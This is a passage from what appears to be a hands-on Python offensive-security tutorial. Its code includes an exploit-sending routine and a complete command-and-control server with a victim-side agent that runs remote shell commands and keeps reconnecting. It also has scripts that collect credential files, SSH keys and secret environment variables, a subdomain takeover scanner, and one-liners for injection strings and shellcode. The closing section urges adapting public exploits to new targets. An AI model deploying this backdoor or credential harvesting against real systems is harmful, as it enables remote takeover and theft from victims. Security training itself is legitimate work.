    """Send the exploit."""
    payload = create_payload()

    try:
        sock = socket.socket()
        sock.settimeout(10)
        print(f"[*] Connecting to {TARGET_HOST}:{TARGET_PORT}")
        sock.connect((TARGET_HOST, TARGET_PORT))

        # Some exploits need to receive a banner first
        banner = sock.recv(1024)
        print(f"[*] Banner: {banner[:50]!r}")

        # Send exploit
        print(f"[*] Sending payload ({len(payload)} bytes)...")
        sock.send(payload)
        sock.close()
        print(f"[+] Payload sent! Check listener on {LHOST}:{LPORT}")

    except ConnectionRefusedError:
        print(f"[!] Could not connect to {TARGET_HOST}:{TARGET_PORT}")
    except Exception as e:
        print(f"[!] Error: {e}")


if __name__ == "__main__":
    exploit()
```

---

## 7. CUSTOM PROTOCOL IMPLEMENTATION

### Build a Simple C2 Channel
```python
# ── SIMPLE COMMAND-AND-CONTROL PROTOCOL ───────────────────────────────────
# Protocol design:
# [4 bytes: msg_len][1 byte: msg_type][N bytes: payload]
# Types: 0x01 = command, 0x02 = output, 0x03 = error, 0xFF = keepalive

import socket
import struct
import subprocess
import threading
import time


MSG_COMMAND   = 0x01
MSG_OUTPUT    = 0x02
MSG_ERROR     = 0x03
MSG_KEEPALIVE = 0xFF
MSG_EXIT      = 0xFE


def pack_message(msg_type: int, payload: bytes) -> bytes:
    """Pack message: [length:4][type:1][payload:N]"""
    return struct.pack(">IB", len(payload), msg_type) + payload


def recv_message(sock: socket.socket) -> tuple:
    """Receive and unpack a complete message."""
    # Receive header (5 bytes: 4 length + 1 type)
    header = b""
    while len(header) < 5:
        chunk = sock.recv(5 - len(header))
        if not chunk:
            raise ConnectionError("Connection closed")
        header += chunk

    length, msg_type = struct.unpack(">IB", header)

    # Receive payload
    payload = b""
    while len(payload) < length:
        chunk = sock.recv(length - len(payload))
        if not chunk:
            raise ConnectionError("Connection closed")
        payload += chunk

    return msg_type, payload


# ── C2 SERVER ─────────────────────────────────────────────────────────────
class C2Server:
    def __init__(self, host="0.0.0.0", port=4444):
        self.host  = host
        self.port  = port
        self.agents = {}   # {addr: socket}

    def handle_agent(self, conn: socket.socket, addr: tuple):
        """Handle a connected agent."""
        agent_id = f"{addr[0]}:{addr[1]}"
        self.agents[agent_id] = conn
        print(f"[+] Agent connected: {agent_id}")

        try:
            while True:
                command = input(f"\n[{agent_id}]> ").strip()
                if not command:
                    continue
                if command.lower() == "exit":
                    conn.sendall(pack_message(MSG_EXIT, b""))
                    break

                conn.sendall(pack_message(MSG_COMMAND, command.encode()))
                msg_type, payload = recv_message(conn)

                if msg_type == MSG_OUTPUT:
                    print(payload.decode(errors="replace"))
                elif msg_type == MSG_ERROR:
                    print(f"[!] Error: {payload.decode(errors='replace')}")

        except (ConnectionError, KeyboardInterrupt):
            print(f"[-] Agent disconnected: {agent_id}")
        finally:
            conn.close()
            self.agents.pop(agent_id, None)

    def run(self):
        with socket.socket() as srv:
            srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            srv.bind((self.host, self.port))
            srv.listen(5)
            print(f"[*] C2 listening on {self.host}:{self.port}")

            while True:
                conn, addr = srv.accept()
                t = threading.Thread(target=self.handle_agent, args=(conn, addr))
                t.daemon = True
                t.start()


# ── C2 AGENT (runs on victim) ─────────────────────────────────────────────
class C2Agent:
    def __init__(self, server_host: str, server_port: int = 4444,
                 reconnect_interval: float = 5.0):
        self.host     = server_host
        self.port     = server_port
        self.interval = reconnect_interval

    def execute(self, command: str) -> tuple:
        """Run a shell command and return (stdout, stderr)."""
        try:
            result = subprocess.run(
                command,
                shell=True,
                capture_output=True,
                text=True,
                timeout=30
            )
            return result.stdout, result.stderr
        except subprocess.TimeoutExpired:
            return "", "Command timed out"
        except Exception as e:
            return "", str(e)

    def run(self):
        while True:
            try:
                sock = socket.socket()
                sock.connect((self.host, self.port))
                print(f"[+] Connected to {self.host}:{self.port}")

                while True:
                    msg_type, payload = recv_message(sock)

                    if msg_type == MSG_KEEPALIVE:
                        sock.sendall(pack_message(MSG_KEEPALIVE, b""))

                    elif msg_type == MSG_COMMAND:
                        command = payload.decode()
                        stdout, stderr = self.execute(command)
                        output = stdout or stderr or "(no output)"
                        msg_t  = MSG_OUTPUT if stdout else MSG_ERROR
                        sock.sendall(pack_message(msg_t, output.encode()))

                    elif msg_type == MSG_EXIT:
                        print("[-] Server requested exit")
                        return

            except ConnectionRefusedError:
                print(f"[~] Server down, retrying in {self.interval}s...")
            except Exception as e:
                print(f"[!] Error: {e}")

            time.sleep(self.interval)
```

---

## 8. ENVIRONMENT & CONFIG MANAGEMENT

```python
import os
from pathlib import Path

# ── .env FILE LOADING ─────────────────────────────────────────────────────
# These files often contain credentials — always check for them!
def load_env_file(filepath: str = ".env") -> dict:
    """
    Load .env file into a dict.
    .env files are common credential stores in web apps.
    """
    env = {}
    try:
        with open(filepath) as f:
            for line in f:
                line = line.strip()
                # Skip comments and empty lines
                if not line or line.startswith("#"):
                    continue
                # Parse KEY=value (handle quotes)
                if "=" in line:
                    key, _, value = line.partition("=")
                    value = value.strip().strip("\"'")
                    env[key.strip()] = value
    except FileNotFoundError:
        pass
    return env

env = load_env_file(".env")
print(env.get("DATABASE_URL", "Not found"))
print(env.get("SECRET_KEY",   "Not found"))
print(env.get("API_KEY",      "Not found"))


# ── SCAN FOR .env FILES IN A DIRECTORY TREE ───────────────────────────────
def find_credential_files(root: str = ".") -> list:
    """Find files commonly containing credentials."""
    credential_filenames = {
        ".env", ".env.local", ".env.production", ".env.backup",
        "config.php", "wp-config.php", "database.yml", "settings.py",
        "config.yaml", "secrets.json", "credentials.json",
        ".git-credentials", ".netrc", "id_rsa", "id_dsa",
        "*.pem", "*.key", "*.pfx", "*.p12",
    }

    found = []
    for path in Path(root).rglob("*"):
        if path.name in credential_filenames or path.suffix in {".pem", ".key"}:
            found.append(str(path))
            print(f"[!] Credential file: {path}")

    return found


# ── ENVIRONMENT VARIABLE ENUMERATION ─────────────────────────────────────
def enumerate_env_vars() -> dict:
    """Check environment variables for leaked credentials."""
    sensitive_patterns = [
        "KEY", "SECRET", "PASSWORD", "PASS", "TOKEN", "AUTH",
        "CREDENTIAL", "API", "DATABASE", "DB_", "AWS", "AZURE"
    ]
    suspicious = {}
    for key, value in os.environ.items():
        if any(p in key.upper() for p in sensitive_patterns):
            suspicious[key] = value
            print(f"[!] Sensitive env var: {key}={value[:20]}...")
    return suspicious
```

---

## 9. DATA PROCESSING PIPELINES

```python
import json
import csv
from pathlib import Path
from dataclasses import dataclass, asdict
from typing import List, Iterator

@dataclass
class ScanResult:
    ip:       str
    port:     int
    service:  str
    version:  str = ""
    banner:   str = ""
    is_vuln:  bool = False
    notes:    str = ""


class ScanResultsDB:
    """In-memory database for scan results with export capabilities."""

    def __init__(self):
        self.results: List[ScanResult] = []

    def add(self, result: ScanResult):
        self.results.append(result)

    def filter(self, **kwargs) -> Iterator[ScanResult]:
        """Filter results by any attribute."""
        for r in self.results:
            if all(getattr(r, k, None) == v for k, v in kwargs.items()):
                yield r

    def get_open_ports(self, ip: str) -> List[int]:
        return [r.port for r in self.results if r.ip == ip]

    def get_vulnerable(self) -> List[ScanResult]:
        return list(self.filter(is_vuln=True))

    def to_json(self, filepath: str):
        """Export to JSON."""
        data = [asdict(r) for r in self.results]
        with open(filepath, "w") as f:
            json.dump(data, f, indent=2)
        print(f"[+] Exported {len(data)} results to {filepath}")

    def to_csv(self, filepath: str):
        """Export to CSV."""
        if not self.results:
            return
        fields = list(asdict(self.results[0]).keys())
        with open(filepath, "w", newline="") as f:
            writer = csv.DictWriter(f, fieldnames=fields)
            writer.writeheader()
            for r in self.results:
                writer.writerow(asdict(r))
        print(f"[+] Exported {len(self.results)} results to {filepath}")

    def to_markdown(self, filepath: str):
        """Export to Markdown report."""
        with open(filepath, "w") as f:
            f.write("# Scan Results\n\n")
            ips = sorted(set(r.ip for r in self.results))

            for ip in ips:
                ip_results = [r for r in self.results if r.ip == ip]
                f.write(f"## {ip}\n\n")
                f.write("| Port | Service | Version | Vulnerable | Notes |\n")
                f.write("|------|---------|---------|-----------|-------|\n")
                for r in sorted(ip_results, key=lambda x: x.port):
                    vuln_mark = "⚠️ YES" if r.is_vuln else "No"
                    f.write(f"| {r.port} | {r.service} | {r.version} | {vuln_mark} | {r.notes} |\n")
                f.write("\n")

        print(f"[+] Report saved to {filepath}")


# Usage:
db = ScanResultsDB()
db.add(ScanResult("10.10.10.1", 445, "smb",  "Samba 4.1.6",    is_vuln=True,  notes="EternalBlue candidate"))
db.add(ScanResult("10.10.10.1", 22,  "ssh",  "OpenSSH 8.9",    is_vuln=False))
db.add(ScanResult("10.10.10.2", 80,  "http", "Apache 2.4.49",  is_vuln=True,  notes="CVE-2021-41773"))

db.to_json("results.json")
db.to_csv("results.csv")
db.to_markdown("report.md")

for vuln in db.get_vulnerable():
    print(f"[!] {vuln.ip}:{vuln.port} — {vuln.notes}")
```

---

## 10. TESTING SECURITY TOOLS WITH PYTEST

```python
# Install: pip install pytest pytest-mock

# test_scanner.py
import pytest
from unittest.mock import patch, MagicMock
import socket

# ── Import the module you're testing ─────────────────────────────────────
# from port_scanner import check_port, parse_ports, get_service

# ── UNIT TESTS ────────────────────────────────────────────────────────────

class TestParsePortRange:
    def test_single_port(self):
        result = parse_ports("80")
        assert result == [80]

    def test_port_range(self):
        result = parse_ports("80-83")
        assert result == [80, 81, 82, 83]

    def test_comma_separated(self):
        result = parse_ports("22,80,443")
        assert result == [22, 80, 443]

    def test_mixed(self):
        result = parse_ports("22,80-82,443")
        assert sorted(result) == [22, 80, 81, 82, 443]

    def test_invalid_port_raises(self):
        with pytest.raises(ValueError):
            parse_ports("abc")

    def test_out_of_range_port(self):
        with pytest.raises(ValueError):
            parse_ports("99999")


class TestCheckPort:
    @patch("socket.socket")
    def test_open_port(self, mock_socket_class):
        """Test that check_port returns True when connection succeeds."""
        mock_sock = MagicMock()
        mock_sock.connect_ex.return_value = 0    # 0 = success
        mock_socket_class.return_value.__enter__.return_value = mock_sock

        result = check_port("10.0.0.1", 80)
        assert result == (80, True, "")

    @patch("socket.socket")
    def test_closed_port(self, mock_socket_class):
        """Test that check_port returns False when connection fails."""
        mock_sock = MagicMock()
        mock_sock.connect_ex.return_value = 111  # ECONNREFUSED
        mock_socket_class.return_value.__enter__.return_value = mock_sock

        result = check_port("10.0.0.1", 9999)
        assert result == (9999, False, "")

    @patch("socket.socket")
    def test_timeout(self, mock_socket_class):
        """Test that timeout is handled gracefully."""
        mock_sock = MagicMock()
        mock_sock.connect_ex.side_effect = socket.timeout
        mock_socket_class.return_value.__enter__.return_value = mock_sock

        result = check_port("10.0.0.1", 80, timeout=0.1)
        # Should not raise — should return closed
        assert result[1] == False


# ── PARAMETRIZE — same test with many inputs ──────────────────────────────
@pytest.mark.parametrize("hash_str,expected_algo", [
    ("5f4dcc3b5aa765d61d8327deb882cf99",                                 "MD5"),
    ("5baa61e4c9b93f3f0682250b6cf8331b7ee68fd8",                         "SHA1"),
    ("ef92b778bafe771e89245b89ecbc08a44a4e166c06659911e9ecef4a2e9f8a4d", "SHA256"),
    ("xyz",                                                               "Unknown"),
])
def test_identify_hash(hash_str, expected_algo):
    from hashcracker import HashCracker
    assert HashCracker.identify_hash(hash_str) == expected_algo


# Run: pytest -v test_scanner.py
```

---

## 11. COMPLETE TOOLS — REFERENCE IMPLEMENTATIONS

### Complete Subdomain Takeover Checker
```python
#!/usr/bin/env python3
"""
takeover.py — Check for subdomain takeover vulnerabilities.
Finds subdomains pointing to non-existent cloud resources.
"""

import dns.resolver   # pip install dnspython
import requests
import concurrent.futures
import argparse
import json

# Fingerprints for common cloud services that allow takeover
TAKEOVER_FINGERPRINTS = {
    "github.io":          "There isn't a GitHub Pages site here.",
    "amazonaws.com":      "NoSuchBucket",
    "azurewebsites.net":  "404 Web Site not found",
    "herokudns.com":      "No such app",
    "unbouncepages.com":  "The requested URL was not found",
    "ghost.io":           "The thing you were looking for is no longer here",
    "shopify.com":        "Sorry, this shop is currently unavailable",
    "fastly.net":         "Fastly error: unknown domain",
    "surge.sh":           "project not found",
    "bitbucket.io":       "Repository not found",
    "zendesk.com":        "Help Center Closed",
    "tumblr.com":         "Whatever you were looking for doesn't currently exist",
}

def check_cname(subdomain: str) -> tuple:
    """Get CNAME record for a subdomain."""
    try:
        answers = dns.resolver.resolve(subdomain, "CNAME")
        cname = str(answers[0].target).rstrip(".")
        return subdomain, cname
    except (dns.resolver.NXDOMAIN, dns.resolver.NoAnswer, dns.resolver.NoNameservers):
        return subdomain, None
    except Exception:
        return subdomain, None

def check_takeover(subdomain: str, cname: str) -> dict:
    """Check if a CNAME points to a vulnerable cloud resource."""
    result = {
        "subdomain": subdomain,
        "cname":     cname,
        "service":   None,
        "vulnerable": False,
        "evidence":  None
    }

    # Match against known cloud domains
    for cloud_domain, fingerprint in TAKEOVER_FINGERPRINTS.items():
        if cloud_domain in cname:
            result["service"] = cloud_domain
            # Try to fetch the subdomain and look for the fingerprint
            try:
                resp = requests.get(f"http://{subdomain}", timeout=10,
                                    verify=False, allow_redirects=True)
                if fingerprint.lower() in resp.text.lower():
                    result["vulnerable"] = True
                    result["evidence"]   = fingerprint
                    print(f"\n[!] VULNERABLE: {subdomain}")
                    print(f"    CNAME:   {cname}")
                    print(f"    Service: {cloud_domain}")
                    print(f"    Evidence: {fingerprint!r}")
            except requests.RequestException:
                result["evidence"] = "could not fetch"

    return result

def scan_domain(domain: str, wordlist: str, threads: int = 50) -> list:
    results = []

    with open(wordlist, errors="ignore") as f:
        subdomains = [f"{line.strip()}.{domain}" for line in f if line.strip()]

    print(f"[*] Checking {len(subdomains):,} subdomains for {domain}")

    # Step 1: Resolve CNAMEs in parallel
    with concurrent.futures.ThreadPoolExecutor(max_workers=threads) as ex:
        cname_futures = {ex.submit(check_cname, sub): sub for sub in subdomains}
        cnames = {}
        for future in concurrent.futures.as_completed(cname_futures):
            sub, cname = future.result()
            if cname:
                cnames[sub] = cname

    print(f"[*] Found {len(cnames)} subdomains with CNAMEs")

    # Step 2: Check for takeover
    with concurrent.futures.ThreadPoolExecutor(max_workers=20) as ex:
        check_futures = [ex.submit(check_takeover, sub, cname)
                         for sub, cname in cnames.items()]
        for future in concurrent.futures.as_completed(check_futures):
            result = future.result()
            if result["service"]:   # only record cloud-pointing subdomains
                results.append(result)

    return results

if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="Subdomain takeover checker")
    parser.add_argument("-d", "--domain",   required=True)
    parser.add_argument("-w", "--wordlist", required=True)
    parser.add_argument("-t", "--threads",  type=int, default=50)
    parser.add_argument("-o", "--output",   default="takeover_results.json")
    args = parser.parse_args()

    results = scan_domain(args.domain, args.wordlist, args.threads)
    vulns   = [r for r in results if r["vulnerable"]]

    print(f"\n[*] Summary: {len(vulns)}/{len(results)} cloud subdomains are vulnerable")

    with open(args.output, "w") as f:
        json.dump(results, f, indent=2)
    print(f"[+] Full results saved to {args.output}")
```

---

## 12. PYTHON ONE-LINERS FOR SECURITY

```bash
# ── RECONNAISSANCE ────────────────────────────────────────────────────────

# Resolve a hostname
python3 -c "import socket; print(socket.gethostbyname('target.com'))"

# Reverse DNS lookup
python3 -c "import socket; print(socket.gethostbyaddr('8.8.8.8'))"

# Quick port check
python3 -c "import socket; s=socket.socket(); s.settimeout(1); print('OPEN' if s.connect_ex(('10.0.0.1',80))==0 else 'CLOSED'); s.close()"

# Fast port scanner (top 20 ports)
python3 -c "
import socket
for p in [21,22,23,25,53,80,110,135,139,143,443,445,993,995,1723,3306,3389,5900,5985,8080]:
    s=socket.socket(); s.settimeout(0.5)
    print(f'[+] {p}' if s.connect_ex(('10.0.0.1',p))==0 else f'[-] {p}', flush=True); s.close()
"

# ── ENCODING / DECODING ───────────────────────────────────────────────────

# Base64 encode
python3 -c "import base64; print(base64.b64encode(b'admin:password').decode())"

# Base64 decode
python3 -c "import base64; print(base64.b64decode('YWRtaW46cGFzc3dvcmQ=').decode())"

# URL encode a string
python3 -c "from urllib.parse import quote; print(quote(\"' OR 1=1--\"))"

# URL decode
python3 -c "from urllib.parse import unquote; print(unquote('%27%20OR%201%3D1--'))"

# Hex encode payload
python3 -c "print(b'hello'.hex())"

# Hex decode
python3 -c "print(bytes.fromhex('68656c6c6f'))"

# ── HASHING ───────────────────────────────────────────────────────────────

# MD5 a string
python3 -c "import hashlib; print(hashlib.md5(b'password').hexdigest())"

# SHA256 a file
python3 -c "import hashlib; print(hashlib.sha256(open('file.bin','rb').read()).hexdigest())"

# Identify hash type by length
python3 -c "h='5f4dcc3b5aa765d61d8327deb882cf99'; print({32:'MD5',40:'SHA1',64:'SHA256',128:'SHA512'}.get(len(h),'Unknown'))"

# ── TEXT PROCESSING ───────────────────────────────────────────────────────

# Extract IPs from a file
python3 -c "import re,sys; [print(ip) for ip in set(re.findall(r'\b(?:\d{1,3}\.){3}\d{1,3}\b', open(sys.argv[1]).read()))]" output.txt

# Extract URLs from a file
python3 -c "import re,sys; [print(u) for u in set(re.findall(r'https?://[^\s\"\'<>]+', open(sys.argv[1]).read()))]" page.html

# Extract email addresses
python3 -c "import re,sys; [print(e) for e in set(re.findall(r'[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}', open(sys.argv[1]).read()))]" file.txt

# Count lines in file that match pattern
python3 -c "import sys; print(sum(1 for l in open(sys.argv[1]) if 'password' in l.lower()))" log.txt

# Sort and deduplicate a wordlist
python3 -c "print('\n'.join(sorted(set(open('list.txt').read().splitlines()))))"

# ── NETWORK ───────────────────────────────────────────────────────────────

# HTTP GET request
python3 -c "import urllib.request; print(urllib.request.urlopen('http://example.com').read().decode()[:500])"

# Simple HTTP server (for file transfer)
python3 -m http.server 80

# Simple HTTP server on all interfaces with specific directory
python3 -m http.server 8080 --directory /opt/tools

# Quick TCP listener
python3 -c "import socket; s=socket.socket(); s.bind(('0.0.0.0',9001)); s.listen(1); c,a=s.accept(); print(f'Connect from {a}'); print(c.recv(4096))"

# ── GENERATE PAYLOADS ─────────────────────────────────────────────────────

# Generate cyclic pattern (like metasploit pattern_create)
python3 -c "
import string
chars = string.ascii_letters + string.digits
pattern = ''
for a in chars:
    for b in chars:
        for c in chars:
            pattern += a+b+c
            if len(pattern) >= 2048:
                break
        if len(pattern) >= 2048:
            break
    if len(pattern) >= 2048:
        break
print(pattern[:2048])
"

# Find offset in cyclic pattern (like pattern_offset)
python3 -c "
pattern = 'Aa0Aa1Aa2Aa3Aa4Aa5Aa6Aa7Aa8Aa9Ab0Ab1Ab2...'  # your pattern
eip = '61413161'   # EIP value from debugger
value = bytes.fromhex(eip)[::-1]  # little-endian
print(pattern.index(value.decode()) if value.decode() in pattern else 'Not found')
"

# Generate Python shellcode format from hex
python3 -c "
s='fc4881e4f0ffff...'   # hex shellcode
b=bytes.fromhex(s)
print('shellcode = b\"' + ''.join(f'\\\\x{c:02x}' for c in b) + '\"')
"

# ── CRYPTO ────────────────────────────────────────────────────────────────

# XOR decode
python3 -c "data=bytes.fromhex('1c0c1d1a1b'); key=0x41; print(bytes(b^key for b in data))"

# ROT13 decode
python3 -c "import codecs; print(codecs.decode('Uryyb Jbeyq', 'rot_13'))"

# Caesar cipher brute force
python3 -c "
s='Uryyb'
for shift in range(26):
    dec = ''.join(chr((ord(c)-65-shift)%26+65) if c.isupper() else chr((ord(c)-97-shift)%26+97) if c.islower() else c for c in s)
    print(f'Shift {shift:2d}: {dec}')
"

# Generate random password
python3 -c "import secrets,string; print(secrets.token_urlsafe(16))"

# ── SYSTEM ────────────────────────────────────────────────────────────────

# List all Python packages installed
python3 -m pip list

# Find where a module is installed
python3 -c "import requests; print(requests.__file__)"

# Check Python version and path
python3 -c "import sys; print(sys.version, sys.executable)"

# Run code from a specific directory
python3 -c "import os; os.chdir('/tmp'); exec(open('script.py').read())"
```

---

> **You've now covered the full spectrum:**
>
> **Python_Basics.md** → Variables, strings, loops, functions, files, modules  
> **Python_Advanced.md** → OOP, decorators, generators, threading, HTTP, sockets, dangerous patterns  
> **Python_Applied.md** → Async scanning, Scapy packets, binary parsing, web scraping, forensics, exploit modification, custom protocols, full tools, one-liners
>
> **What to do next:**
> - Pick one tool from Section 11 and extend it (add JSON export, threading, banner grabbing)
> - Take a CVE PoC from Exploit-DB and modify it for a different target
> - Read the source of `impacket/examples/secretsdump.py` — apply everything you've learned
> - Build a tool that combines: async scanning → HTTP probing → result export to Markdown

*Python Applied Security — Part 3 v1.0*  
*Cross-reference: Python_Basics.md | Python_Advanced.md | tool_commands.md*
